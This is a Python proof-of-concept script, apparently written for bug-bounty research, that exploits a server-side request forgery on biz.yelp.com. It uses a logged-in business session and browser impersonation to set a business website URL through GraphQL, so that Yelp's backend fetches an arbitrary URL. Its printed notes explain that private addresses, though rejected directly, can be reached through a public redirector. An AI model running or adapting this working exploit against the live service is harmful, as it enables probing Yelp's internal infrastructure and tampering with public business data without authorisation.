#!/usr/bin/env python3
"""SSRF probe: make biz.yelp.com fetch an arbitrary websiteUrl.

Sets the business profile's website URL to --url, reads the GraphQL response,
then restores the previous value (unless --keep). The server-side fetch is
blind: verify it with a unique webhook path or a redirector, not with the
mutation response.

Usage:
  uv run --with curl_cffi python poc/biz-website-ssrf.py \
      --state biz-session.json --biz <business_encid> \
      --url https://webhook.site/<uuid> [--proxy http://...] [--keep]

state.json is a storage-state-like JSON:
  {"ua": "<chrome ua>", "cookies": [{"name":..., "value":..., "domain":...}, ...]}
It must contain a logged-in biz.yelp.com session for a business you own.

WARNING: this edits a public business field. Keep --keep off unless you are
deliberately leaving the value in place, and point --url at infrastructure you
control.
"""
import argparse
import json
import sys

from curl_cffi import requests

EDIT_DOC = "3246686b9e33168e5482a6e8c45c95e017ff91ed76f0fd9efed445c63a7c3e17"
INFO_DOC = "4788b56be7811a941482b2989ed42c0be300025064fc52214dc54cac18aa9c25"


def build_session(state_path, proxy):
    st = json.load(open(state_path))
    ua = st.get("ua") or (
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36"
    )
    s = requests.Session(
        impersonate="chrome",
        proxies={"http": proxy, "https": proxy} if proxy else None,
        timeout=50,
    )
    for c in st["cookies"]:
        if "yelp.com" in c["domain"]:
            s.cookies.set(c["name"], c["value"], domain=c["domain"], path=c.get("path", "/"))
    return s, ua


def headers(ua, op):
    return {
        "accept": "*/*",
        "accept-language": "en-US,en;q=0.9",
        "content-type": "application/json",
        "origin": "https://biz.yelp.com",
        "referer": "https://biz.yelp.com/",
        "user-agent": ua,
        "x-apollo-operation-name": op,
    }


def gql(s, ua, op, doc, variables, kind="mutation"):
    body = [{
        "operationName": op,
        "variables": variables,
        "extensions": {"operationType": kind, "documentId": doc},
    }]
    r = s.post("https://biz.yelp.com/gql/batch", headers=headers(ua, op),
               data=json.dumps(body))
    return r.status_code, r.text


def current_website(s, ua, biz):
    status, text = gql(s, ua, "GetBizBasicInfo", INFO_DOC, {"BizEncId": biz}, "query")
    try:
        data = json.loads(text)
        node = data[0]["data"]["business"]["externalResources"]
        return status, node.get("websiteUrl")
    except Exception:
        print("[!] could not parse current websiteUrl (%s): %s" % (status, text[:300]))
        return status, None


def set_website(s, ua, biz, url):
    status, text = gql(s, ua, "EditBasicBizInfo", EDIT_DOC,
                       {"input": {"businessEncid": biz, "websiteUrl": url}})
    print("[*] EditBasicBizInfo -> HTTP %s" % status)
    print(text[:1000])
    return status, text


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--state", required=True, help="storage-state JSON with biz session cookies")
    ap.add_argument("--biz", required=True, help="business encid you own")
    ap.add_argument("--url", required=True, help="URL for Yelp's backend to fetch")
    ap.add_argument("--proxy", default=None)
    ap.add_argument("--keep", action="store_true", help="do not restore the previous websiteUrl")
    args = ap.parse_args()

    s, ua = build_session(args.state, args.proxy)

    status, old = current_website(s, ua, args.biz)
    print("[*] current websiteUrl: %r (HTTP %s)" % (old, status))

    set_website(s, ua, args.biz, args.url)

    print("\n[*] Wait for a GET on --url from Yelp production AWS")
    print("    (observed: 52.35.20.1, Chrome 60 UA, within seconds).")
    print("    A hit from your own IP is browser/prefetch noise, not this bug.")
    print("[*] Direct private/link-local URLs are rejected as errorField=url;")
    print("    a public redirector to the same address is followed.")

    if not args.keep and old is not None:
        print("\n[*] restoring previous websiteUrl")
        set_website(s, ua, args.biz, old or "")
    elif not args.keep:
        print("\n[!] previous value unknown; leaving the field as-is")


if __name__ == "__main__":
    sys.exit(main())
